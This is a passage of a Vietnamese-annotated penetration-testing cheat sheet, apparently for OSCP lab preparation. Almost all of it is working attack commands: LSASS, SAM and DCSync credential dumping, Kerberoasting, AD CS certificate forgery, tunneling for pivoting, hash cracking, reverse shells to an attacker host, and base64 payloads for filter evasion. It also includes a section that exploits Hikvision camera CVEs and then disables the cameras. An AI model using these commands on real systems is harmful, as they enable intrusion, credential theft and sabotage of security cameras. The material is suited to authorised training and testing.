dir C:\Windows\Temp /a 2>nul   # script, installer, dump hay de o day
dir C:\Temp /a 2>nul
Get-ChildItem "C:\Windows\Temp","C:\Temp" -ErrorAction SilentlyContinue | `
  Where-Object {$_.Extension -in ".txt",".log",".ini",".xml",".bat",".ps1"}
```

---

## DUMP CREDENTIALS

```bash
impacket-secretsdump USER:PASS@IP              # dump SAM, LSA secrets tu Kali
impacket-secretsdump -hashes :NTLM_HASH USER@IP   # Pass-the-Hash

.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"   # plaintext tu LSASS

# Dump LSASS khong can Mimikatz (tranh AV detection)
Get-Process lsass | Select Id   # lay PID
rundll32 C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\temp\lsass.dmp full
impacket-secretsdump -security lsass.dmp LOCAL

# SAM dump
reg save HKLM\SAM C:\temp\sam.hive
reg save HKLM\SYSTEM C:\temp\system.hive
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

impacket-secretsdump -just-dc DOMAIN/DA_USER:PASS@DC_IP   # DCSync — can Domain Admin

# Credential Spray
netexec smb SUBNET/24 -u USER -p PASS --continue-on-success
evil-winrm -i IP -u Administrator -H NTLM_HASH
impacket-psexec -hashes :NTLM_HASH Administrator@IP
```

---

## ACTIVE DIRECTORY

### BloodHound
```bash
bloodhound-python -u USER -p PASS -d DOMAIN.LOCAL -ns DC_IP -c All   # thu thap data
sudo neo4j start && bloodhound &   # khoi dong

# Queries quan trong:
# "Shortest Paths to Domain Admins"       ← BAT DAU DAY
# "Find Principals with DCSync Rights"
# "Shortest Path from Owned Principals"   sau khi mark owned nodes
# Cypher: MATCH (u:User) WHERE u.hasspn=true RETURN u.name   ← Kerberoastable
```

### Kerberos Attacks
```bash
# Kerberoast — tim service account co SPN → crack offline
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC_IP -request -outputfile kerb.txt
hashcat -m 13100 kerb.txt rockyou.txt

# AS-REP Roast — user khong can pre-authentication
impacket-GetNPUsers DOMAIN/ -dc-ip DC_IP -usersfile users.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt

# Pass-the-Ticket
impacket-getTGT DOMAIN/USER:PASS -dc-ip DC_IP   # lay TGT
export KRB5CCNAME=USER.ccache                    # set bien moi truong
impacket-psexec -k -no-pass DOMAIN/USER@TARGET
```

### AD CS — Rat pho bien trong OSCP!
```bash
# ESC1 — template cho phep SAN bat ky → gia mao Administrator
certipy find -u user@corp.local -p pass -dc-ip DC_IP -vulnerable -stdout

certipy req -u user@corp.local -p pass -ca CORP-CA \
  -template VulnerableTemplate \
  -upn administrator@corp.local -dc-ip DC_IP
# → administrator.pfx

certipy auth -pfx administrator.pfx -dc-ip DC_IP
# → NT hash cua Administrator → Pass-the-Hash ngay!

# LAPS — doc local admin password tu LDAP
netexec ldap DC_IP -u USER -p PASS --module laps

# ACL Abuse — GenericAll tren user → dat lai password
net rpc password TARGET_USER NewPass123! -U DOMAIN/ATTACKER%AttackerPass -S DC_IP
```

---

## THREE-ZONE PIVOTING

**`/etc/proxychains4.conf`:**
```ini
dynamic_chain
quiet_mode       # an noise |S-chain|...
#proxy_dns       # comment ra — nhieu tool loi neu de bat

[ProxyList]
socks5 127.0.0.1 1080   # Layer 1 (Vung 2)
socks5 127.0.0.1 1081   # Layer 2 (Vung 3) — them khi co hop thu 2
```

### SSH Tunneling
```bash
# Local Port Forward (-L): forward port tu target ve Kali
# ssh -L LOCAL_PORT:INTERNAL_IP:INTERNAL_PORT USER@JUMP_IP
ssh -L 8080:192.168.1.100:80 user@10.10.10.5
# → Kali truy cap localhost:8080 = 192.168.1.100:80 qua jump 10.10.10.5

# Dynamic SOCKS5 (-D): tao proxy cho proxychains
ssh -D 1080 user@10.10.10.5    # tao SOCKS5 tren port 1080
proxychains nmap -sT -Pn 192.168.1.0/24   # scan subnet noi bo

# Reverse (-R): tu target tunnel ve Kali (khi khong SSH duoc vao target)
ssh -R 4444:127.0.0.1:4444 kali@KALI_IP   # chay tren TARGET

ssh -D 1080 -N -f user@IP   # -N = khong exec, -f = background, keep alive
```

### Chisel
```bash
# QUAN TRONG: 2 ben phai cung version!

# Layer 1: Kali → Vung 2
./chisel server -p 8989 --reverse --socks5         # [KALI] cho agent ket noi nguoc
./chisel client KALI_IP:8989 R:1080:socks          # [PIVOT1] R: = reverse

# Layer 2: Kali → Vung 2 → Vung 3
./chisel server -p 9999 --reverse --socks5         # [PIVOT1]
proxychains ./chisel client PIVOT1_IP:9999 R:1081:socks   # [PIVOT2]

.\chisel.exe client KALI_IP:8989 R:1080:socks      # Windows target
```

### Ligolo-ng
```bash
# [KALI] Setup
sudo ip tuntap add user kali mode tun ligolo   # tao interface ao
sudo ip link set ligolo up                     # bat interface
./proxy -selfcert -laddr 0.0.0.0:11601        # khoi proxy server

# [TARGET]
./agent -connect KALI_IP:11601 -ignore-cert

# [KALI Console] sau khi agent ket noi:
session → ifconfig → start
sudo ip route add 192.168.100.0/24 dev ligolo   # them route

# Dung tool truc tiep KHONG can proxychains!
nmap -sT -Pn 192.168.100.10
```

### netsh portproxy (Windows)
```powershell
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 \
  connectaddress=192.168.1.100 connectport=4444   # forward port
netsh interface portproxy show all
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

---

## PASSWORD CRACKING

### Nhan dang hash — vi du hash THUC TE de crack

| Vi du hash day du | Loai | hashcat -m | john --format |
|-------------------|------|------------|---------------|
| `aad3b435b51404eeaad3b435b51404ee` | NTLM (blank password) | 1000 | nt |
| `8846f7eaee8fb117ad06bdd830b7586c` | NTLM | 1000 | nt |
| `jsmith::CORP:1122334455667788:aabbccddeeff00112233:0101000000000000...` | NTLMv2 (Responder) | 5600 | netntlmv2 |
| `$6$rounds=5000$saltsalt$IxDD3jeyz...86chars` | sha512crypt (/etc/shadow) | 1800 | sha512crypt |
| `$2y$12$QjSH496pcT5CEbzjD/vtVeH03tfHKFy36d4J0Ltp3lRtee9HDxY3K` | bcrypt | 3200 | bcrypt |
| `$1$salt$yMeIFL4E3lF0HhsHV.2m90` | md5crypt | 500 | md5crypt |
| `$krb5tgs$23$*svc_sql$CORP.LOCAL$corp.local/svc_sql*$a1b2c3...$e5f6a7...` | Kerberoast | 13100 | krb5tgs |
| `$krb5asrep$23$jsmith@CORP.LOCAL:a1b2c3...` | AS-REP Roast | 18200 | krb5asrep |
| `$keepass$2*31000*0*abc123...*def456...` | KeePass | 13400 | keepass |
| `$ANSIBLE_VAULT;1.1;AES256...` | Ansible Vault | 16900 | — |
| `$zip2$*0*3*0*abc...*def...*` | ZIP | 13600 | zip |

```bash
hash-identifier <<< "HASH_HERE"   # tu nhan dang hash type
hashid "HASH_HERE"
hashcat "HASH_HERE"               # khong co -m → tu goi y mode
```

### Giai phau hash — cau truc tung loai

**NTLM:** `8846f7eaee8fb117ad06bdd830b7586c`
- 32 hex chars. KHONG co prefix, KHONG co salt
- = MD4(UTF-16LE(password))
- **Crack cuc nhanh** — hang ti hash/giay tren GPU!

**NTLMv2:** `jsmith::CORP:1122334455667788:aabbccddeeff...:0101000000...`
- Phan 1: `jsmith` = username | Phan 2: `CORP` = domain
- Phan 3: `1122334455667788` = NTLM challenge (8 bytes hex)
- Phan 4: `aabbccddeeff...` = HMAC-MD5 response | Phan 5: `0101...` = blob
- **Copy NGUYEN DONG** tu Responder log — bi cat dong se khong crack duoc!

**sha512crypt:** `$6$rounds=5000$saltsalt$IxDD3jeyz...`
- `$6$` = sha-512 | `rounds=5000$` = so vong lap (optional, mac dinh 5000)
- `saltsalt` = salt (toi da 16 ky tu) | 86 ky tu hash base64
- **KHONG crack /etc/shadow** — cuc cham, tim cach khac

**bcrypt:** `$2y$12$QjSH496pcT5CEbzjD/vtVeH03tfHKFy36d4J0Ltp3lRtee9HDxY3K`
- `$2y$` = PHP bcrypt (cung co $2a$, $2b$)
- `12` = cost factor = 2^12 = 4096 vong ma hoa
- **Cuc cham** ke ca GPU — chi crack neu password don gian

**Kerberoast:** `$krb5tgs$23$*svc_sql$CORP.LOCAL$...*$enc1$enc2`
- `23` = RC4 encryption | co **SPN** = service account
- Mode **13100** | Nho: tgs=13100, asrep=18200

**AS-REP Roast:** `$krb5asrep$23$jsmith@CORP.LOCAL:enc_data...`
- Giong Kerberoast nhung KHONG co SPN (day la user binh thuong)
- Mode **18200** | Pre-auth bi disable tren tai khoan nay

**KeePass:** `$keepass$2*31000*0*seed_hex*enc_data`
- keepass2john them prefix `dbname:` → **phai sed bo** truoc khi dung hashcat!
- `*31000` = so vong AES (cao → crack cham hon)

### Hashcat commands
```bash
hashcat -m 1000  ntlm.txt rockyou.txt              # NTLM
hashcat -m 5600  ntlmv2.txt rockyou.txt            # NTLMv2
hashcat -m 1800  shadow.txt rockyou.txt            # sha512crypt (tranh dung)
hashcat -m 13100 kerb.txt rockyou.txt              # Kerberoast
hashcat -m 18200 asrep.txt rockyou.txt             # AS-REP Roast
hashcat -m 13400 keepass_clean.txt rockyou.txt     # KeePass (da bo prefix)
hashcat -m 3200  bcrypt.txt rockyou.txt            # bcrypt (rat cham)

hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule   # rules
hashcat -m 1000 ntlm.txt rockyou.txt --force   # VM khong co GPU

hashcat -m 1000 ntlm.txt --show   # xem ket qua da crack
```

### John the Ripper
```bash
john --wordlist=rockyou.txt hash.txt              # auto-detect format
john --format=nt --wordlist=rockyou.txt ntlm.txt
john --format=netntlmv2 --wordlist=rockyou.txt ntlmv2.txt
john --show hash.txt   # xem ket qua (luu tai ~/.john/john.pot)

# File extraction — convert → hash → crack
ssh2john id_rsa > id_rsa.hash && john id_rsa.hash --wordlist=rockyou.txt
zip2john file.zip > zip.hash && john zip.hash --wordlist=rockyou.txt
rar2john file.rar > rar.hash && john rar.hash --wordlist=rockyou.txt
keepass2john db.kdbx > kp.hash && john kp.hash --wordlist=rockyou.txt
ansible2john vault_file > vault.hash && john vault.hash --wordlist=rockyou.txt

# KeePass voi hashcat (phai bo prefix)
keepass2john db.kdbx > kp.hash
sed 's/^[^:]*://' kp.hash > kp_clean.hash   # bo "dbname:" prefix
hashcat -m 13400 kp_clean.hash rockyou.txt
```

### Loi hay gap khi crack

| Loi | Nguyen nhan | Fix |
|-----|-------------|-----|
| "No hashes loaded" | File trong hoac sai format | `cat hash.txt` kiem tra |
| Speed = 0 | Mode sai | Dung `hash-identifier` kiem tra lai |
| "Separator unmatched" | NTLMv2 bi cat dong | Copy NGUYEN DONG tu Responder log |
| john khong ra ket qua | Auto-detect sai format | Them `--format=TYPE` ro rang |
| "Token length exception" | Hash bi cat hoac con prefix | Copy day du, hoac sed bo prefix |
| Kerberoast fail | Nham mode | $krb5tgs$=13100, $krb5asrep$=18200 |

---

## REVERSE SHELL

```bash
nc -lvnp 4444                     # listener Kali
rlwrap nc -lvnp 4444              # them arrow keys, history

bash -c 'bash -i >& /dev/tcp/KALI/4444 0>&1'   # bash reverse shell

python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("KALI",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

msfvenom -p linux/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f elf -o shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f exe -o shell.exe

# Upgrade shell len TTY day du (Linux)
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z → stty raw -echo; fg → export TERM=xterm
stty rows 50 columns 200   # set kich thuoc terminal
```

---

## OT/ICS — TAT CAMERA (BONUS LAB)

> **Flow:** Ghep flag tu cac may → password giai nen → nhan file + IP subnet moi → scan camera → khai thac → tat 3 camera.

```bash
# Buoc 1: Giai nen voi password ghep tu flags
unzip -P "PASSWORD_GHEP" bonus.zip
7z x bonus.7z -pPASSWORD_GHEP
openssl enc -d -aes-256-cbc -in bonus.enc -out bonus.tar -k PASSWORD_GHEP

# Buoc 2: Scan tim camera
nmap -sV -p 80,443,554,8080,8554,8000,37777,34567 SUBNET/24 --open
# 554 = RTSP video stream | 8000 = Hikvision SDK | 37777 = Dahua

# Nhan dang hang camera:
# :8000 / /doc/page/login.asp → Hikvision
# :37777 / /RPC2 → Dahua

# Default creds (thu truoc tien):
# Hikvision: admin:12345  admin:admin  admin:Admin12345
# Dahua:     admin:admin  admin:(blank)  888888:888888

# Buoc 3: CVE exploit
# Hikvision Unauthenticated RCE — CVE-2021-36260:
curl -s "http://IP/SDK/webLanguage" --data '<?xml version="1.0"?><language>$(id)</language>'
# Hikvision Auth Bypass — CVE-2017-7921:
curl "http://IP/system/deviceInfo?auth=YWRtaW46MTIZNDU="   # base64("admin:12345")
searchsploit hikvision && searchsploit dahua camera

# Buoc 4: Tat camera
# Hikvision API — reboot
curl -u admin:12345 "http://IP/ISAPI/System/reboot" -X PUT
# Hikvision API — tat stream
curl -u admin:12345 "http://IP/ISAPI/Streaming/channels/101" \
  -X PUT -d '<StreamingChannel><enabled>false</enabled></StreamingChannel>'
# Dahua API
curl -u admin: "http://IP/cgi-bin/configManager.cgi?action=setConfig&Encode[0].Enable=false"

ffprobe rtsp://IP:554/stream      # verify camera da tat: "Connection refused" = OK
```

---

## PYTHON PORT SCANNER — QUA TUNNEL / PROXYCHAINS

> **Tai sao dung Python thay nmap qua tunnel?**
> nmap SYN scan can raw socket → KHONG qua duoc SOCKS proxy. Python TCP connect() hoat dong hoan toan qua proxychains/Chisel/Ligolo.

```bash
# Chay:
proxychains python3 scan.py 192.168.100.5          # top ports
proxychains python3 scan.py 192.168.100.5 top      # explicit top
proxychains python3 scan.py 192.168.100.5 1-65535  # all ports
proxychains python3 scan.py 192.168.100.5 80,443,8080  # specific ports

# Ligolo-ng → KHONG can proxychains, chay thang:
python3 scan.py 192.168.100.5
```

```python
# scan.py — TCP connect scanner, tuong thich 100% qua SOCKS proxy
import socket, sys
from concurrent.futures import ThreadPoolExecutor

TOP_PORTS = [21,22,23,25,53,80,88,110,111,135,139,143,
             389,443,445,465,587,636,993,995,1433,1521,
             2049,3306,3389,5432,5900,5985,6379,8080,
             8443,8888,9090,9200,27017]

BANNER_PORTS = {21,22,25,80,110,143,443,3306,5432,6379,8080}

def scan(host, port, timeout=2):
    try:
        s = socket.socket()
        s.settimeout(timeout)
        s.connect((host, port))
        banner = ""
        if port in BANNER_PORTS:
            try: banner = s.recv(256).decode(errors='ignore').strip()[:60]
            except: pass
        s.close()
        return port, True, banner
    except:
        return port, False, ""

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 scan.py HOST [top|1-1024|80,443,8080]")
        sys.exit(1)
    host = sys.argv[1]
    arg  = sys.argv[2] if len(sys.argv) > 2 else "top"
    if arg == "top":
        ports = TOP_PORTS
    elif "-" in arg:
        s,e = arg.split("-"); ports = range(int(s), int(e)+1)
    else:
        ports = [int(p) for p in arg.split(",")]
    print(f"[*] Scanning {host} ({len(ports)} ports)...")
    with ThreadPoolExecutor(max_workers=min(100, len(ports))) as ex:
        results = list(ex.map(lambda p: scan(host, p), ports))
    open_ports = [(p,b) for p,ok,b in results if ok]
    if not open_ports:
        print("[-] No open ports found")
    for p,b in sorted(open_ports):
        print(f"[+] {p:5}/tcp  OPEN  {b}")

if __name__ == "__main__":
    main()
```

```python
# sweep.py — tim host UP trong subnet
# proxychains python3 sweep.py 192.168.100.0/24
# proxychains python3 sweep.py 192.168.100.0/24 22,80,445
import socket, sys
from concurrent.futures import ThreadPoolExecutor
from ipaddress import IPv4Network

PROBE_PORTS = [22, 80, 135, 139, 443, 445, 3389, 8080]

def probe(ip, ports, timeout=1):
    for port in ports:
        try:
            s = socket.socket()
            s.settimeout(timeout)
            s.connect((str(ip), port))
            s.close()
            return str(ip), port
        except: pass
    return None, None

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 sweep.py 192.168.1.0/24 [ports]")
        sys.exit(1)
    subnet = sys.argv[1]
    ports = [int(p) for p in sys.argv[2].split(",")] if len(sys.argv) > 2 else PROBE_PORTS
    hosts = list(IPv4Network(subnet, strict=False).hosts())
    print(f"[*] Sweeping {subnet} ({len(hosts)} hosts)...")
    with ThreadPoolExecutor(max_workers=50) as ex:
        results = list(ex.map(lambda ip: probe(ip, ports), hosts))
    found = [(ip,p) for ip,p in results if ip]
    if not found: print("[-] No hosts up")
    for ip,p in found:
        print(f"[+] {ip}  (port {p} open)")

if __name__ == "__main__":
    main()
```

**One-liner — khong can file:**
```bash
# Scan 1 host top ports
proxychains python3 -c "
import socket
from concurrent.futures import ThreadPoolExecutor
host='192.168.100.5'
ports=[21,22,80,135,139,443,445,1433,3306,3389,5985,6379,8080,8443]
def s(p):
    try: c=socket.create_connection((host,p),timeout=2); c.close(); return p
    except: return None
with ThreadPoolExecutor(50) as e:
    [print(f'OPEN {p}/tcp') for p in e.map(s,ports) if p]
"

# Sweep subnet qua 1 port (SMB 445)
proxychains python3 -c "
import socket
from concurrent.futures import ThreadPoolExecutor
subnet='192.168.100'; port=445
def s(i):
    ip=f'{subnet}.{i}'
    try: c=socket.create_connection((ip,port),timeout=1); c.close(); return ip
    except: return None
with ThreadPoolExecutor(50) as e:
    [print(f'UP: {ip}') for ip in e.map(s,range(1,255)) if ip]
"
```

---

## FILE TRANSFER

```bash
wget http://KALI/file -O /tmp/file   # Linux download
curl http://KALI/file -o /tmp/file
python3 -m http.server 80            # HTTP server tren Kali

certutil -urlcache -split -f http://KALI/file.exe C:\temp\file.exe   # Windows
iwr http://KALI/file.exe -OutFile C:\temp\file.exe                   # PowerShell

impacket-smbserver share . -smb2support   # SMB server tren Kali
# Target Windows: copy \\KALI_IP\share\file.exe C:\temp\
```

---

## KILL / RECOVERY

```bash
fuser -k 4444/tcp      # kill tat ca process tren port 4444 (Linux)
fuser -k 8989/tcp      # Chisel server port
pkill -f "chisel server"    # kill theo ten process
pkill -9 -f chisel          # -9 = force kill
pgrep -a chisel             # tim PID + command

# Kill SSH tunnel bi frozen: nhan Enter → ~ → .
kill $(ps aux | grep "ssh -[NfDLR]" | awk '{print $2}')

netstat -ano | findstr :4444           # Windows: tim PID giu port
taskkill /F /PID 1234                  # Windows: force kill
taskkill /F /IM chisel.exe /T          # kill ca child processes

# Screen/tmux — tranh mat shell
screen -S oscp_shell   # tao session
# Ctrl+A → D            detach (giu shell song)
screen -r oscp_shell   # reattach
tmux new -s oscp && tmux attach -t oscp   # tmux manh hon
```

---

## TRICKS & QUICK WINS

```bash
# Default credentials — thu truoc tien luon!
# admin:admin | admin:password | root:root
# Tomcat: tomcat:tomcat | tomcat:s3cret
# Jenkins: admin:admin  hoac  cat /var/lib/jenkins/secrets/initialAdminPassword
# Grafana: admin:admin | GitLab: root:5iveL!fe
# Redis/MongoDB/Elasticsearch: thuong khong co password!

# Web Quick Tricks
curl -H "X-Forwarded-For: 127.0.0.1" http://IP/admin    # bypass IP restriction
?admin=true | ?role=admin | ?isAdmin=1 | ?debug=1        # parameter tampering

echo "COMMAND" | base64 -w0   # encode payload bypass WAF/filter
# Chay: echo BASE64 | base64 -d | bash

curl -s http://IP/ | grep -i "<!--\|pass\|token\|secret"  # check source code

# GTFObins — sudo escape nhanh: https://gtfobins.github.io/
sudo find . -exec /bin/sh \;
sudo vim -c ':!/bin/bash'
sudo python3 -c 'import os; os.system("/bin/bash")'

# AppLocker bypass (Windows) — thu run exe tu path duoc whitelist
# C:\Windows\Tasks\  C:\Windows\Temp\  C:\Windows\System32\spool\drivers\color\
```

**Restricted Shell Escape (rbash):**
```bash
# Dau hieu: "-rbash: command not allowed"

python3 -c 'import os; os.system("/bin/bash")'   # escape qua Python
vi                                                # → :!/bin/bash
nano                                              # → Ctrl+R → Ctrl+X → bash
ssh user@IP -t "bash --noprofile"                # escape qua SSH option

export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin   # fix PATH
```

---

## LOI PHO BIEN

- SYN scan qua proxychains → dung **-sT** (TCP connect, khong dung SYN raw)
- Ping qua proxychains → them **-Pn** (skip ping, dung TCP)
- Khac version Chisel 2 ben → tunnel fail ngay lap tuc
- Quen mo firewall truoc khi khoi Chisel server
- Co SeImpersonatePrivilege → **GodPotato ngay!**
- Brute force qua nhieu → **account lockout!** (can than voi AD)
- Quen screenshot ngay sau khi lay flag
- Thay card mang thu 2 → **pivot NGAY!**
- Bo qua port la (8080, 9000, 8888...) → check het!
- Chuyen may khi chua dump xong creds → mat co hoi spray!

---

## CHECKLIST MOI MAY

```
[ ] nmap -p- → save → nmap -sV -sC tren ports tim duoc
[ ] Voi moi service: enum → version → searchsploit
[ ] Web: gobuster + ffuf + .git exposure + backup files
[ ] SMB: null session → list shares → doc tat ca file
[ ] FTP: thu anonymous login
[ ] SSH: thu creds tim duoc, default creds
[ ] Vao duoc: id → sudo -l → SUID → cron → linpeas
[ ] PrivEsc xong: dump /etc/shadow → dump creds → reuse spray
[ ] ifconfig → ip route → phat hien subnet moi?
[ ] Subnet moi → dat pivot NGAY (Chisel hoac Ligolo-ng)
[ ] Pivot xong → scan subnet moi → lap lai tu dau
```
